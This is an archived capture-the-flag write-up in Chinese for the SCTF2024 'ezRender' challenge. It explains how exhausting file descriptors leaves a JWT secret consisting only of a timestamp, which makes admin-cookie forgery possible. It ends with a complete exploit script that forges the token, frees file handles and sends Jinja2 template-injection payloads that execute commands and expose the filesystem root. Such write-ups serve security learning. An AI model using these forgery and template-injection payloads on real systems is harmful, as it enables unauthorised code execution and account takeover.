---
title: SCTF2024 ezRender
author: Infernity
blog_name: Infernity's Blog
blog_url: https://infernity.top/
source_url: https://infernity.top/2024/10/07/SCTF2024
published_at: '2024-10-07'
archived_at: '2026-12-28'
category: 10-ctf-writeups
tags:
- WPs
summary: 'ezRender这道题主要是成为admin，要成为admin就要伪造cookie，要伪造cookie就要获取jwt密钥。 jwt密钥生成逻辑： 123456789101112131415161718192021import
  timeclass User(): def __init__(self,name,passwor...'
license: 版权归原作者所有
content_hash: sha256:e32d7b2bb973650c70b932feff3a3d8164735ea65573c01f01fd955b03041145
---

> **原文标题**：SCTF2024 ezRender
> **作者 / 博客**：Infernity（[Infernity's Blog](https://infernity.top/)）
> **原文链接**：<https://infernity.top/2024/10/07/SCTF2024>
> **发布日期**：2024-10-07 ｜ **归档日期**：2026-12-28
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# ezRender

这道题主要是成为admin，要成为admin就要伪造cookie，要伪造cookie就要获取jwt密钥。

jwt密钥生成逻辑：

```python
import time
class User():
    def __init__(self,name,password):
        self.name=name
        self.pwd = password
        self.Registertime=str(time.time())[0:10]
        self.handle=None

        self.secret=self.setSecret()

    def handler(self):
        self.handle = open("/dev/random", "rb")     #从/dev/random文件获取一个随机数
    def setSecret(self):
        secret = self.Registertime     #获取当前时间
        try:
            if self.handle == None:
                self.handler()
            secret += str(self.handle.read(22).hex())  #key是时间+随机数
        except Exception as e:
            print("this file is not exist or be removed")
        return secret
```

时间很好搞定，随机数咋办呢？

原本我的理解是**通过不断向/dev/random发送随机数请求，用光熵，它就不会生成随机数了。**这里歪打正着了。

但其实后面出题人给了提示：`ulimit -n =2048`

这个值是linux中限制打开文件数量的，也就是说，我每次创建一个新用户，就会打开一次/dev/random，而这里open没close，文件并不会关闭。一直创建新用户直到两千多个用户时，代码就会因为文件打开数量的限制，而无法打开/dev/random，也就无法获取随机数，从而这个用户的jwt key只有时间了，我们也就可以把它的身份改成admin从而执行后面的行动。

在admin路由，可以渲染模版，像49这种纯字符型的模版可以成功渲染，但是需要渲染“高级”一点的代码就不行了，这是因为之前把文件打开数量塞满了，渲染模版的时候需要新打开一个文件，这就导致了阻塞，我们需要删除一些用户，然后来释放一些文件，好让我们的模版可以成功渲染。

这个题还不出网弹不了shell，内存马没写成功=-=

一键获得flag exp：

```python
import base64
import json
import time
import jwt
import requests

url = "http://1.95.87.193:39451"
i = 0

while True:
    #register
    i = i + 1
    data = {"username":"admin"+str(i),"password":"123456"}
    resregister = requests.post(url+'/register',json=data)
    print(i)
    print(resregister.text)
    timekey = str(time.time())[0:10]
    print(timekey)

    #login获取cookie
    reslogin = requests.post(url+'/login',json=data)
    token = json.loads(base64.b64decode(reslogin.cookies['Token']))
    secret = token['secret']
    print(secret)

    try:
        # 解码
        decrypt_infor = jwt.decode(secret, timekey, algorithms=['HS256'])
        print(decrypt_infor)
        print("flag")

        #输出加密后的cookie
        secret1 = {"name": "admin"+str(i), "is_admin": "1"}
        verify_c = jwt.encode(secret1, timekey, algorithm='HS256')
        infor = {"name":"admin"+str(i), "secret": verify_c}
        token1 = base64.b64encode(json.dumps(infor).encode()).decode()
        print(token1)
        break
    except:
        pass

#删除user，释放占用的文件
for j in range(1,300):
    data = {"username":"admin"+str(j)}
    res = requests.post(url+'/removeUser',data=data,cookies={"Token":token1})
    print(res.text)

data = {"code":"{{x.__init__.__globals__.__getitem__('__builtins__').__getitem__('ex''ec')(\"setattr(__import__('sys').modules.__getitem__('__main__').__dict__.__getitem__('APP'.lower()),'_static_folder','/')\")}}"}   #将static目录污染到根目录
requests.post(url+'/admin',data=data,cookies={"Token":token1})

data = {"code":"{{g.pop.__globals__.__builtins__.__import__('OS'.lower()).popen('/readflag 2>&1 1>/tmp/res.txt').read()}}"}    #由于它关闭了标准输出，这里将错误输出从定向到res.txt
requests.post(url+'/admin',data=data,cookies={"Token":token1})

res = requests.get(url+'/static/tmp/res.txt')
print(res.text)
```
